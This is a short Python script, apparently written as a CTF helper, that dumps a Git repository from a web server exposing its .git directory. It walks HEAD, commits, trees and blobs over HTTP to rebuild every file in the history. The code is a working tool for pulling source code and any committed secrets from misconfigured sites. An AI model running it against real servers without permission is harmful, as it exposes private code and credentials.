"""Minimaler Git-Dumper über HTTP (ohne Directory-Listing): HEAD -> Commits -> Trees -> Blobs.
Im echten CTF nehmen Spieler dafür z. B. git-dumper oder GitTools."""
import re
import zlib
import requests


def obj(base, sha):
    r = requests.get(f"{base}/.git/objects/{sha[:2]}/{sha[2:]}")
    r.raise_for_status()
    raw = zlib.decompress(r.content)
    header, _, body = raw.partition(b"\0")
    return header.split(b" ")[0].decode(), body


def walk_tree(base, sha, out):
    _, body = obj(base, sha)
    i = 0
    while i < len(body):
        sp = body.index(b" ", i); nul = body.index(b"\0", sp)
        mode, name = body[i:sp], body[sp + 1:nul].decode()
        child = body[nul + 1:nul + 21].hex()
        i = nul + 21
        if mode == b"40000":
            walk_tree(base, child, out)
        else:
            out.append((name, obj(base, child)[1].decode(errors="replace")))


def dump_history(base):
    """Liefert [(commit_msg, [(datei, inhalt), ...]), ...] vom neuesten zum ältesten Commit."""
    ref = requests.get(f"{base}/.git/HEAD").text.split("ref:")[1].strip()
    sha = requests.get(f"{base}/.git/{ref}").text.strip()
    history = []
    while sha:
        _, body = obj(base, sha)
        text = body.decode()
        files = []
        walk_tree(base, re.search(r"^tree (\w+)", text, re.M).group(1), files)
        history.append((text.split("\n\n", 1)[1].strip(), files))
        m = re.search(r"^parent (\w+)", text, re.M)
        sha = m.group(1) if m else None
    return history
